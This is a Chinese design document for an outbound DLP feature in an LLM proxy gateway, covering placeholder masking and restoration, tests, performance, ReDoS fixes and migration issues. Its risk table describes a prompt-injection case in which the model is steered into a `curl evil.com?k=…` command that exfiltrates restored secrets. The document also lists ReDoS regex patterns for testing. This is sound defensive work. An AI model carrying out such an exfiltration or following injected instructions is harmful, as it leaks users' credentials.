### 8.10 管理界面

新页面 `src/app/[locale]/settings/data-protection/`，结构参照 `settings/request-filters` 与 `settings/sensitive-words`，界面文字全部走 next-intl（5 种语言）。

| 标签页 | 内容 | 期次 |
|---|---|---|
| 内置规则 | 检测器开关、动作、参数表单（由 `builtins` 接口返回的 schema 生成） | P1 |
| 豁免名单 | 默认账号、占位值、主机白名单、自定义前缀、额外 scheme | P1 |
| 词典 | 自定义敏感词（字面量） | P1 |
| 测试台 | 粘贴文本或请求 JSON，高亮命中、展示脱敏与还原结果和耗时 | P1 |
| 自定义正则 | 编辑器、样例、基准结果、生命周期、版本历史 | P2 |
| 统计 | 按规则展示命中次数、耗时、影子模式结果 | P2 |

测试台是规则维护中最常用的工具，应最先做。

### 8.11 规则包导入导出

导出格式为 JSON：规则定义、样例、元数据。有 CI 的团队可以把规则放进 git 并跑测试，再导入；界面上的修改也能导出回 git。

---

## 9. 失败语义

| 场景 | `failMode=closed`（默认） | `failMode=open` |
|---|---|---|
| 扫描或脱敏抛异常 | 拒绝请求，返回明确的错误码（不回显内容） | 放行原文，记审计与告警 |
| 发出前校验发现缺少戳记 | 始终拒绝（视为 bug） | 始终拒绝（视为 bug） |
| 还原抛异常 | 保留占位符并记审计（这是安全方向的失败） | 同左 |
| `dlpMode=audit` | 不拦截，只记录 | 同左 |

现有的 guard 出错时都直接放行（例如 `sensitive-word-guard.ts:73`）。DLP 在 `enforce` 模式下出错放行就等于泄露，因此默认值相反（待决 D-3）。

---

## 10. 审计与可观测性

- **每个请求：** 通过现有的 `session.addSpecialSetting` 写入 `message_request.specialSettings`，格式如下，**无需改表**：

  ```json
  {"type":"dlp","hit":true,"counts":{"SECRET":2,"DBHOST":1},"ruleIds":["db.uri"],"restored":3,"unresolved":0,"ms":4}
  ```

- **禁止原值出现在：** 日志、审计记录、`specialSettings`、`blockedReason`、错误响应、测试台接口的访问日志。
- **指标：** 每个请求的扫描耗时与字节数，每条规则的命中次数与耗时，`unresolved` 比例，段级缓存命中率。

---

## 11. 性能

**实测数据**（原型，仅数据库连接检测器；本机，Bun 1.3.14，7 次取中位数）：

| 语料 | 大小 | 命中数 | 耗时 |
|---|---|---|---|
| 本仓库真实文件（见附录 A.2） | 0.81 MB | 7 | 29 ms |
| 以代码为主的合成语料 | 1.07 MB | 307 | 30 ms |
| 极端情况：每行都有连接信息 | 0.80 MB | 20611 | 166 ms |
| 早期版本（无预筛，O(n²) 处理重叠与拼接） | 0.80 MB | 20919 | 约 4000 ms |

**目标** `[待全量基准验证]`：
- 冷启动全量扫描不超过 60 ms/MB。
- 有段级缓存时，每轮增量 p50 不超过 5 ms。

**手段：**
- 预筛硬约束（§6.3）。
- **段级缓存：** 进程内 LRU，key 为 `sha256(文本段) + rulesetVersion`，值为命中区间。占位符在应用时按 `scopeKeyId` 现算，因此缓存可跨租户共享。缓存只放内存，不落盘，按字节数设上限。Claude Code 的历史每轮追加，旧段全部命中缓存，实际只扫新增内容。
- 同一请求内策略相同的多次发送复用结果（§4.2）。
- 脱敏需要复制 body，内存占用需计入现有的内存准入估算（`src/lib/body-store/allocation-estimate.ts`）。

---

## 12. 其他出站路径与静态存储

| 对象 | 处理 | 期次 |
|---|---|---|
| Langfuse | `telemetryMasked=true` 时只发送脱敏后的 `forwardedRequestBody`，不发送 `request.message` 和 `request.log` | P1 |
| 工作总结（每日、周期） | 发给 LLM 前，对 io-log 文本做一次不可逆脱敏 | P2 |
| MCP 透传 | 工具入参走同一引擎 | P2 |
| 会话调试快照 | `maskAtRest=true` 时 before 快照也存脱敏版本 | P2 |
| 响应体存储、io-log 响应、replay 缓存 | 因为还原位于响应链最后一步（§4.3），这些存储天然是脱敏版本 | P1 |
| io-log 请求 | 存的是用户输入原文；随 `maskAtRest` 处理 | P2 |

---

## 13. 模块与改动清单

```
src/lib/dlp/                                     [x] = 已在增量 ① 实现（PR #3）
  engine.ts               [x] 检测器装配、整请求脱敏、还原（增量 ②：规则快照、热加载、rulesetVersion）
  types.ts                [x]
  token.ts                [x] HMAC 生成占位符；碰撞加长；占位符还原
  keys.ts                 [x] DLP_MASTER_KEY → HKDF 派生
  resolve.ts              [x] 优先级、重叠判断（位图）、值传播
  request-walker.ts       [x] Claude / OpenAI Chat / Responses / Gemini 字段遍历
  detectors/
    scan.ts               [x] 按行预筛、行索引
    values.ts             [x] 取值排除规则（模板、代码特征、示例值、环回地址等）
    credentials.ts        [x] 凭据格式、Bearer / Basic、PEM 私钥
    db-connection.ts      [x] URI / JDBC / ADO.NET / libpq / CLI / SQL，非数据库 URL 中的 user:token@
    key-value.ts          [x] env / YAML / JSON / k8s 键值（凭据键与数据库键共用）
    dictionary.ts         [x] 字面量词典（无量词交替，线性）
    pii-cn.ts             （P2）
    custom-regex.ts       （P2）带护栏
  vault.ts                会话映射：Redis + AES-GCM（P2）
  segment-cache.ts        段级 LRU（P2）
  validators.ts           Luhn、身份证校验位、统一社会信用代码（P2）
  restorer/               text.ts sse-claude.ts sse-openai-chat.ts sse-responses.ts json.ts（增量 ③）
  guardrails/             sample-runner.ts benchmark-worker.ts corpus/（P2）
  audit.ts                写入 specialSettings；统计（增量 ②）
src/app/v1/_lib/proxy/dlp-guard.ts              扫描 + block（+ P3 可信路由）
src/app/v1/_lib/proxy/guard-pipeline.ts         CHAT_PIPELINE 插入 dlpScan
src/app/v1/_lib/proxy/forwarder.ts              合并 serializeOutboundBody；applyOutboundDlp；发出前校验
src/app/v1/_lib/proxy/response-handler.ts       接入 DlpRestorer
src/lib/langfuse/emit-proxy-trace.ts            telemetryMasked
src/lib/redis/pubsub.ts                         CHANNEL_DLP_RULES_UPDATED
src/drizzle/schema.ts                           dlp_rules、dlp_rule_versions、system_settings 新列
src/repository/dlp-rules.ts
src/actions/dlp-rules.ts
src/app/api/v1/resources/dlp-rules/、src/app/api/v1/dlp/
src/app/[locale]/settings/data-protection/
messages/{zh-CN,zh-TW,en,ja,ru}/                i18n
tests/unit/dlp/、tests/integration/dlp/
```

---

## 14. 分期

**P1：凭据 + 数据库连接信息，可逆脱敏上线**

P1 分四个增量合入：① 检测引擎与请求体遍历器 → ② 出站咽喉 → ③ 响应还原 → ④ 管理面。增量 ① 已完成（PR #3），实现记录见附录 C。

- L1 引擎：四种格式的字段遍历器加通用回退；优先级、重叠判断、值传播；预筛约束。
- 内置规则包：凭据；数据库连接信息（§6.5.2 中标为 P1 的写法）。
- 自定义词典。
- 出站咽喉 `serializeOutboundBody`；发出前校验；raw passthrough 走 `mask`。
- 可逆还原（只用请求映射）：Claude、OpenAI Chat、Responses 的流式与非流式。
- `dlpMode`（`off` / `audit` / `enforce`）、`failMode`；审计写入 `specialSettings`；Langfuse 只发脱敏版本。
- L2 参数：`system_settings.dlp_config` + 内置检测器覆盖项；REST 接口；界面上的内置规则、豁免名单、词典、测试台四个标签页；i18n。
- 测试：见 §15。
- 数据库 CLI 输出：只统计哪些请求带有数据库查询结果，用于评估第二期范围（待决 D-6）。

**P2：会话映射、个人信息、自定义正则**

- 会话映射（Redis 加密），已知值层，`previous_response_id` 还原。
- 段级缓存。
- 个人信息规则包；数据库查询结果中的个人信息。
- L3 自定义正则及全部护栏：样例、基准、影子模式、版本、回滚、熔断；统计面板；规则包导入导出。
- 工作总结、MCP 透传、`maskAtRest`。
- 数据库检测补全：Oracle TNS / EZConnect、Go DSN、XML property、`.pgpass`。

**P3：按策略路由与增强**

- 按供应商、分组、key 配置策略；高敏内容只允许路由到可信分组（内容不改、模型效果不受影响）。
- 保留格式的占位符（云主机后缀）。
- 可选的 NER 外挂服务。
- 根据 `unresolved` 比例评估 `injectPlaceholderHint`。

---

## 15. 验证方案

1. **埋点出站测试（最关键）：**
   - 在请求中预置一组假密钥，用 mock 上游记录收到的全部字节。
   - 覆盖 Messages、Chat、Responses、Gemini、multipart、`count_tokens`、`compact`、上游 WebSocket、重试、hedge、fake-streaming。
   - 断言这些假密钥在上游收到的内容中一次都不出现。
   - Langfuse 用同样方法测；P2 起加上工作总结和 MCP。
2. **golden 测试：** 使用固定的测试 HMAC key，断言逐字节等于期望输出。原型中 Django 配置被改坏的问题，“不泄露”和“能还原”两条断言都没拦住，因此 golden 是必需的，不能只靠这两条（附录 A.3）。
3. **结构不变量：**
   - 掩码值不能是纯标点或空白。
   - 脱敏后的 JSON body 仍可解析。
   - thinking、signature、各种 id 逐字节不变。
4. **跨轮确定性：** 同一段对话连续两轮，断言脱敏后的历史前缀逐字节相同。
5. **流式拆分：** 用 property-based 测试，把占位符在每一个可能的位置切开，断言流式还原结果与整段还原一致；`partial_json` 的转义正确。
6. **安全：**
   - 其他 key 伪造的占位符不被还原。
   - 日志、审计、`blockedReason`、错误响应中没有命中原值。
   - 测试台接口不记录请求体。
7. **误报门禁（CI）：** 对本仓库的 `src/**/*.ts` 运行全部内置检测器，期望命中为零（原型在四个大文件上已为零，见附录 A.2）。
8. **性能基准（CI）：** 先只出报告；稳定后对 §11 的目标设阈值。
9. **L3 护栏：** 缺少预筛关键字、样例不通过、基准超标的规则无法保存；ReDoS 规则在 worker 中被超时终止。
10. **覆盖率：** 新增代码单元测试覆盖率不低于 80%。提交前按 CLAUDE.md 执行 `bun run build`、`lint`、`lint:fix`、`typecheck`、`test`。

---

## 16. 风险与已知局限

### 16.1 源头治理建议（本功能之外）

- 在客户端用 Claude Code 的 `permissions.deny` 禁止读取 `.env`、`~/.aws/**`、`*.pem` 等文件，密钥根本不会离开开发机。
- 给 agent 使用只读、最小权限的数据库账号；用 IAM 认证或短期凭据，避免在开发机上存放生产库的长期密码。

### 16.2 风险

| 风险 | 说明 | 缓解 |
|---|---|---|
| prompt injection 借还原外带密钥 | 被注入的指令让模型把占位符拼进 `curl evil.com?k=DLP_SECRET_…`，网关还原后，客户端会把真实密钥发出去。这不比不脱敏更糟，但脱敏也挡不住这种攻击 | 文档中写明；必要时对含外部 URL 的工具调用只还原白名单类型（P3 评估） |
| 模型改写占位符 | 大小写变化、截断等导致无法还原，agent 可能把占位符写进文件 | `unresolved` 审计与告警；`injectPlaceholderHint`；可选严格模式 |
| 缓存整体失效 | 首次开启 DLP、修改规则、修改前缀、轮换 HMAC 密钥时，prompt cache 都会失效一次 | `rulesetVersion` 日志提示；选在低峰期操作 |
| 数据库查询结果 | `psql -c "select * from customers"` 的输出整批进入 `tool_result`。连接信息脱敏覆盖不到这一块 | P2 个人信息检测器；P1 先统计；源头治理（§16.1） |
| 弱值与纯字母用户名不传播 | 弱密码（如 `postgres`）和纯字母用户名在正文中再次出现时不替换 | 有意的取舍，阈值可调严，代价是正文被过度替换 |
| 主机语义丢失 | 模型看不出“这是 RDS 的 us-east-1” | P3 可选保留云厂商后缀 |
| 媒体内容 | 图片、PDF 中的敏感信息无法处理 | `unmaskableContent=block` 用于严格场景 |
| 极端密集输入 | 约 166 ms/0.8 MB | 段级缓存；扫描预算；`failMode` |
| replay 跨 key 命中 | 待核（§4.3） | 失败方向安全：内容保持占位符 |

### 16.3 已知检测缺口

- 未加引号、含空格或引号的密码。
- 离数据库锚点超过窗口的 YAML / dict 嵌套块。
- 主机以其他形式出现：解析后的 IP、ssh 别名、`/etc/hosts` 映射。
- §6.5.2 中标为 P2 的写法。
- 姓名、地址、自由文本中的业务机密（规则检测的固有局限）。

---

## 17. 待决事项

下表“建议默认”列为评审前的暂定值，实现按此进行，评审结论若不同再调整。

| 编号 | 问题 | 建议默认 |
|---|---|---|
| D-1 | 哪些上游视为不可信 | P1 全局启用；P3 支持按分组豁免可信供应商 |
| D-2 | 个人信息检测是否进入 P1 | 否，P2 |
| D-3 | 出错时默认拒绝发送 | 是（`failMode=closed`）；`audit` 模式不拦截 |
| D-4 | 管理员看到的会话快照是否脱敏 | 默认否，提供 `maskAtRest` |
| D-5 | 库名默认是否脱敏 | 是，可关 |
| D-6 | 查询结果中的个人信息何时处理 | P1 只统计，P2 上个人信息检测器 |
| D-7 | 主机脱敏是否保留云厂商后缀 | 默认不保留 |
| D-8 | 自定义正则的运行时引擎 | 已定：复用敏感词修复中的分流编译（V8 线性引擎，无新依赖，见附录 B.1）；RE2 仅在线性引擎于 Node 26 不可用时再评估 |
| D-9 | 影子模式默认观察时长 | 24 小时，可手动提前 |
| D-10 | 敏感词 ReDoS（附录 B.1）是否单独先修 | 已修复（独立改动，见附录 B.1） |

---

## 附录 A：原型验证记录

原型是仓库之外的一次性代码（约 650 行 TypeScript），只实现了数据库连接检测器与占位符生成、还原，用于验证 §6.5 的规则。以下语料在 P1 中移入 `tests/unit/dlp/fixtures/`，作为第一批 golden 用例。所有凭据均为虚构。

### A.1 样例语料

每组检查五项：不泄露（“必须替换”中的片段不得出现在输出中）、不过度掩码（“必须保留”中的片段仍在）、两次结果一致、能逐字节还原、掩码值不是纯标点。

| # | 场景 | 必须替换 | 必须保留 |
|---|---|---|---|
| 1 | dotenv：URI（含百分号编码密码）、redis 仅密码、RDS 主机、`DB_USER`、带引号的 `DB_PASSWORD`、`DB_POOL_MAX`、`${DB_PASSWORD}` 引用 | 用户名、密码、主机、`app_rw`、引号内密码 | `DB_POOL_MAX=20`、`${DB_PASSWORD}`、`:5432/`、`:6379/0` |
| 2 | compose（本仓库写法）：`POSTGRES_PASSWORD`；`${DB_USER:-postgres}:${DB_PASSWORD:-…}@${DB_HOST:-postgres}` | 密码默认值、库名默认值 | `${DB_USER:-postgres}`、`${DB_HOST:-postgres}`、`redis://redis:6379` |
| 3 | mongodb 多主机，带 `replicaSet`、`authSource` | 密码、两个主机、库名 | `replicaSet=rs0`、`:27017,` |
| 4 | JDBC mysql（查询参数中的凭据）与 JDBC sqlserver（分号参数） | 主机、库名、用户名、密码 | `useSSL=true`、`encrypt=true`、端口 |
| 5 | `appsettings.json` 中的 ADO.NET 连接串 | 主机（剥离 `tcp:` 与 `,1433`）、库名、用户名、密码 | `Server=tcp:`、`,1433;`、`Encrypt=True;` |
| 6 | libpq 关键字串（psycopg2） | 主机、库名、用户名、密码 | `port=5432`、`sslmode=require` |
| 7 | Django `DATABASES` | `NAME`、`USER`、`PASSWORD`、`HOST` 的值 | `ENGINE` 值、`"PORT": "5432"`、`"PASSWORD": "` 结构 |
| 8 | Spring YAML（`url`、`username`、`password`） | 主机、库名、用户名、密码 | `spring:`、端口 |
| 9 | k8s env 列表 | `DB_HOST`、`DB_PASSWORD` 对应的 value | 所有 `name:` 行、`LOG_LEVEL` 的 value |
| 10 | 命令行：mysql、`PGPASSWORD=… psql`、redis-cli、sqlcmd | 各工具的主机、用户名、密码、库名 | `psql -p 5432`（端口） |
| 11 | SQL：`CREATE USER … WITH PASSWORD`、`ALTER USER … IDENTIFIED BY` | 两个密码 | 语句结构 |
| 12 | 值传播：`.env` 后接 psql 报错与正文，含解码后的密码和另一个 URI | 正文与报错中的主机、密码、用户名，以及解码形式 | `port 5432`、报错文案 |
| 13 | 反例：文档示例 URI、`${VAR}`、`<your-password>`、`HOST=0.0.0.0`、`https://…?user=alice`、`psql -p 5432 -h localhost`、`BYPASS=true`、`process.env.DB_PASSWORD`、模板字符串 URI、`redis-cli -a $REDIS_PASSWORD` | — | 整段逐字节不变 |

### A.2 结果

- 13 组全部通过。
- **真实文件误报检测：** `forwarder.ts`、`response-handler.ts`、`session.ts`、`session-manager.ts`、`.env.example`、`docker-compose.yaml`、`docker-compose.dev.yaml`，共 0.81 MB。
  - 四个 TS 源码文件零命中。
  - 共 7 处命中，全部是 `.env.example` 和 compose 文件中结构位置上的密码与库名，符合规则预期。
- 性能见 §11。

### A.3 原型暴露的缺陷与对应规则

| # | 缺陷 | 后果 | 沉淀为 |
|---|---|---|---|
| 1 | SQL 规则匹配到 `"PASSWORD": "` 中的 `": "` | Django 配置被改坏；但“不泄露”和“能还原”两条断言仍然通过 | §6.5.3 第 3 条；§15 第 2、3 条（golden 与结构不变量） |
| 2 | 示例密码 `postgres` 被传播到全文 | `image: postgres:18`、`postgres://` 的 scheme 被替换，URI 结构被破坏 | §6.5.4 强值传播 |
| 3 | `${DB_USER:-postgres}` 被识别为 `DB_USER:` 键值对 | 掩码值成为 `-postgres}` | §6.5.3 第 2 条 |
| 4 | 区间重叠线性扫描、逐区间拼接字符串，且无预筛 | 0.8 MB 耗时约 4 秒 | §6.2 位图与一次性拼接；§6.3 预筛硬约束 |

### A.4 `safe-regex` 实测

用仓库现有依赖 `safe-regex` 检查原型中出过问题的规则：

```
PASS    URI 规则（预筛前 31 ms/MB，是性能瓶颈之一）
REJECT  KV 规则（逻辑正确，复杂度线性，却被拒）
PASS    SQL v1 规则（即 A.3 第 1 条，把 Django 配置改坏的那条）
REJECT  经典 ReDoS (a+)+$
```

结论：静态复杂度检查既会放行有问题的规则，也会拒绝正常规则，不能作为界面上自定义正则的唯一关卡（§8.3）。

---

## 附录 B：顺带发现的现存问题

### B.1 敏感词正则存在 ReDoS 风险（已修复，D-10）

**原问题**（以 `main` @ `55662ecf` 为准）：
- 保存时只用 `new RegExp()` 检查语法（`src/actions/sensitive-words.ts:65,145`），没有回溯风险检查。
- 更新接口只有在同一次请求里同时传入 `word` 和 `matchType="regex"` 时才校验（`:143`）。单独修改 `word`，或把已有规则改成 regex，都会跳过校验。
- 编译后的正则以回溯引擎在热路径上对每个请求执行（`src/lib/sensitive-word-detector.ts:125`）。

**实测**（本机 Node 24）：风险远比“管理员写出恶意正则”更现实。

| 模式 | `safe-regex` | 回溯引擎实际耗时 |
|---|---|---|
| `.*赌博`（19 万字符单行，无命中） | 放行 | 45,598 ms |
| `.*赌博.*` | 放行 | 48,539 ms |
| `.*代开.*发票` | 放行 | 超过 60 s |
| `(a\|a)+$`、`(a\|aa)+$`、`(\w\|\d)+$`（30 至 40 字符） | 放行 | 约 750 ms，指数增长 |
| `\d+\d+\d+$`（3000 字符） | 放行 | 超过 5 s |
| `(a+)+$` | 拒绝 | 770 ms |

结论：管理员按习惯写一条 `.*赌博.*`，任何用户发一段长单行内容（压缩代码、JSON 类型的 `tool_result` 都会被扫描），就能把 event loop 卡住几十秒。`safe-regex` 只看嵌套量词，补上它也只能挡住其中一类，所以不能照搬 `request-filters` 的做法（`src/actions/request-filters.ts:42,158,351`）。`request-filters` 自身也有同样的残留风险，见 B.4。

**修复：分流编译**（`src/lib/sensitive-word-regex.ts`）：
- **保留在回溯引擎：** 没有范围量词（只允许单字符后接 ≤32 的定长 `{n}`），且 `|` 只出现在顶层。这类模式每个起点的回溯成本以模式长度为上限。字面量列表、手机号、`\d{17}[\dXx]`、带反向引用的简单模式都属于这一类，语义与速度不变。
- **其余走 V8 线性引擎：** 通过 `v8.setFlagsFromString("--enable-experimental-regexp-engine")` 在进程内开启，编译时带 `l` 标志。编译前改写：捕获分组改为非捕获；大于 16 的有界量词拆成等价的几段；字面字符转小写，匹配时对小写文本执行，以模拟 `i`。
- **拒绝：** 反向引用或前瞻与范围量词同时出现；重复次数超过 100；嵌套重复超出引擎上限。
- **保存时与加载时用同一套编译：** 保存时拒绝并返回 i18n 错误码；更新时按合并后的实际值校验；加载时跳过不合格的旧规则，记错误日志，并计入 `getStats().rejectedRegexCount`。

**V8 线性引擎的约束**（实测，对 §8.3 的自定义正则同样适用）：
- 不支持 `i`、`u` 标志，不支持反向引用和前瞻；后顾可以用。
- 有界重复的复制因子上限为 16，嵌套时相乘：`a{0,16}` 可以，`a{0,17}`、`(?:a{0,5}){0,4}` 不行。
- 耗时与“输入长度 × 模式规模”成正比：`x.{0,5000}y` 拆分后在 90 KB 输入上耗时 18.7 s，所以必须限制重复界值。
- 对普通模式比回溯引擎慢约 100 倍：1 MB 文本上，字面量 0.1 ms 对 29.4 ms，三选一 0.4 ms 对 60.8 ms。所以不能所有正则一律走线性引擎。
- Node 26 已证实可用：CI 通过 `.node-version` 使用 Node 26.12.1，与生产镜像（`Dockerfile` runner 阶段）一致，单测 `runtime provides V8's linear regex engine` 在 PR #1 的 CI 中通过。若将来引擎不可用：需要线性引擎的规则在保存时报 `engine_unavailable`，加载时被跳过；回溯安全类规则不受影响。该单测会在 Node 版本升级、能力消失时让 CI 报错。

### B.2 注释与 pipeline 顺序不符

`src/app/v1/_lib/proxy/request-filter.ts:11` 称过滤器“在敏感词检测前执行，便于先脱敏再检测”，但 `guard-pipeline.ts:213-221` 中 `sensitive` 位于 `requestFilter` 之前。应以代码为准修正注释，或评估是否需要调整顺序。

### B.3 CLAUDE.md 中迁移编号描述过时

CLAUDE.md 称 journal“末尾为 `idx=10005`，下一次生成 `10006`”。实际 `drizzle/meta/_journal.json` 末尾已是 `10006`（`10006_rainy_silverclaw`）。已随 B.5 的修复一并更正。

### B.4 request-filters 与 error-rules 的正则仍只靠 `safe-regex` 把关

`request-filters` 的 `text_replace` / `matcher` 正则（`src/lib/request-filter-engine.ts:205,243,391`），以及 `error-rules` 的正则（`src/lib/error-rule-detector.ts:276`、`src/actions/error-rules.ts:132,257`），同样在热路径上对外部输入执行，而 `safe-regex` 会放行 B.1 表中的二次方和指数级模式。建议后续复用 `compileSensitiveWordRegex` 的分流编译。本次修复未涉及这两处。

### B.5 CI 的迁移校验在 `main` 上本就失败

`pr-check` 的 `Code Quality Check` 会执行 `bun run validate:migrations`，报错：

```
Non-monotonic journal 'when': 10000_request_io_log(1781156586164) <= 0124_system_settings_memory_admission(1790674741240)
```

原因是 fork 迁移从 10000 起编号（见 CLAUDE.md 的迁移命名空间约定），在执行顺序上排在上游 0124 之后，但 `when` 时间戳更早，而校验脚本要求严格递增。在未改动任何迁移文件的分支上本地复现了同样的错误，因此它与具体 PR 无关。

**这不只是 CI 告警。** Drizzle 的 PG migrator 只在 `数据库中最大的 created_at < 迁移的 when` 时执行该迁移（`node_modules/drizzle-orm/pg-core/dialect.js:62`），不核对哪些迁移真正执行过；`src/lib/migrate.ts` 原有的修复逻辑只按 hash 校正已执行行的 `created_at`。因此，一旦某个 fork 迁移（例如增量 ② 的 10007）在生产上执行，之后同步进来、但生成时间更早的上游迁移会被静默跳过，相应的表或字段在运行时才报缺失。

**处理（随增量 ② 前置的独立 PR）：**
- `src/lib/migrations/catch-up.ts`：启动迁移时，先按 hash（hash 不同时以 `when` 兜底，覆盖已执行后又被修改过的迁移）找出未执行、且 Drizzle 会跳过的条目；若有，则在一个事务内按 journal 顺序执行全部未执行条目并写入记录，之后 Drizzle 不会再执行任何东西。没有这类条目时不做任何事，行为与原先完全一致。
- `scripts/validate-migrations.mjs`：时间戳改为在两个编号段内分别要求严格递增，并要求全部 `when` 唯一（补跑以 `when` 兜底识别）。顺带修正文件过滤 `^\d{4}_` 漏检 5 位编号 fork 迁移的问题；`10006_rainy_silverclaw.sql` 的 `CREATE TABLE/INDEX` 未加 `IF NOT EXISTS`，因已在生产执行、修改会改变 hash，列入豁免。
- 集成测试 `tests/integration/migration-catch-up-postgres.test.ts` 在真实 PostgreSQL 与 Drizzle 上复现“被跳过”并验证补跑、幂等与回滚。

---

## 附录 C：P1 增量 ① 实现记录（PR #3）

检测引擎与请求体遍历器的实现位于 `src/lib/dlp/`，测试位于 `tests/unit/lib/dlp/`。以下记录实现过程中相对原型与本文前述设计的变化。后续增量与 P2 的自定义正则须遵守这些规则。

### C.1 泄露类缺陷：未加引号的值被截断

原型的取值字符集把 `#`、`,`、`;` 都当作值的结束符，于是 `DB_PASSWORD=Xk9#mQ2$vL` 只替换了 `Xk9`，`#mQ2$vL` 原样发给上游。golden 样例里这个密码带了引号，所以原型阶段没有暴露。修正后的规则：

- `#` 只有在前面有空白时才算注释（dotenv、YAML、shell 均如此），值中间的 `#` 属于值。
- 密码和 token 类（`SECRET`）的未加引号值一直取到空白或引号为止，不在 `,` `;` 处截断，宁可多替换，也不漏半截。与邻近文本的重叠由优先级更高的结构化检测器裁决。主机、用户名、库名仍以 `,` `;` 为界，以适应 JS 对象字面量。
- 只去掉末尾不配对的闭括号和末尾的 `:` `,` `;`，`${env.X}` 这类配对的写法保留。

### C.2 线性化：检测器自身不能成为 ReDoS 入口

原型移植时审出 4 处 O(n²) 隐患：

| 位置 | 问题 | 修正 |
|---|---|---|
| URI 扫描 | 在一段很长、不含空白的文本里，每遇到一个 `://` 都会从头扫到结尾 | 匹配之后从匹配末尾继续往后找，不回头重扫；单个 URI 最长 2048 字符 |
| ADO.NET 候选正则 | `[^…]*;[^…]*` 两段可重叠 | 按引号切分成段，再按 `;` 线性切分，不用正则 |
| 锚点 `ENGINE.*(…)` | 一行里 `ENGINE` 反复出现时退化 | 拆成两次 `includes` 判断 |
| 值传播 | 复杂度为“值数 × 全文长度” | 最多传播 256 个值；超出时 `stats.propagationTruncated` 置为 true |

C.1 的修正本身又引入了同类问题：每次匹配都向后延伸最多 1 KiB，`pwd=x;pwd=x;…`（48 万字符）耗时 1236 ms。修正方法：记录已延伸覆盖的区间，后续落在区间内的匹配直接跳过；逐字符判断改用 charCode 比较。修正后为 27 ms。同理，PEM 检测改用只向前移动的 END 指针，避免“大量 BEGIN 而没有 END”时退化。`redos.test.ts` 用 15 组对抗输入固化了这些约束。

### C.3 误报：代码不是配置

仓库源码（1253 个文件、11.3 MB）作为语料时，初版命中 104 处，全部是误报。修正后为 0 处（`src/lib/dlp` 自身的规则表除外），并由 `false-positives.test.ts` 作为常驻门禁。主要规则：

- **收窄键名：** 单独的 `pass`（注释里常见 “First pass:”）不再算密码键，带前缀的 `DB_PASS` 仍算；`credentials` 不再算凭据键（fetch 选项 `credentials: "include"`）。
- **代码特征：** 以下情况不视为值：纯标点（`token === "x"` 会留下 `==`）、含 `||` `&&` `=>` `==` `?.` `??` 等运算符、下标访问（`ARGV[1]`）、全大写常量名、对代码对象的成员访问（`url.hostname`、`dbConfig.host`）、类型名（`string`、`any` 等）、值与键同名、`this.` / `self.` 开头的键。
- **模板与示例值：** `${...}`（含成员访问）、`{env:X}`、以 `<...>` 开头的值、`your-*`、`*-here`、`example*`、`changeme`、`xxx` 等。
- **token 类键的值：** 至少 8 个字符，且含数字或特殊符号。只由字母和 `-` `_` `.` 组成的值（`x-goog-api-key`、`trimmedNewApiAccessToken`）视为标识符。代价是只由字母组成的随机 token 会漏判；已知格式的凭据另由格式规则识别，不受影响。

### C.4 其他

- **HKDF salt 与项目名解耦：** salt 一旦部署就不能再改，改了所有占位符和会话映射都会失效，因此取与项目名无关的常量 `outbound-dlp-v1`。
- **测试中的假凭据：** 一律在运行时拼接生成，源码中不出现形似真实凭据的字面量，以免触发 GitHub 推送保护和密钥扫描。
- **度量：** 正常代码约 48 ms/MB；`src/lib/dlp` 覆盖率为语句 94.75%、行 96.78%、函数 96%、分支 88.75%。
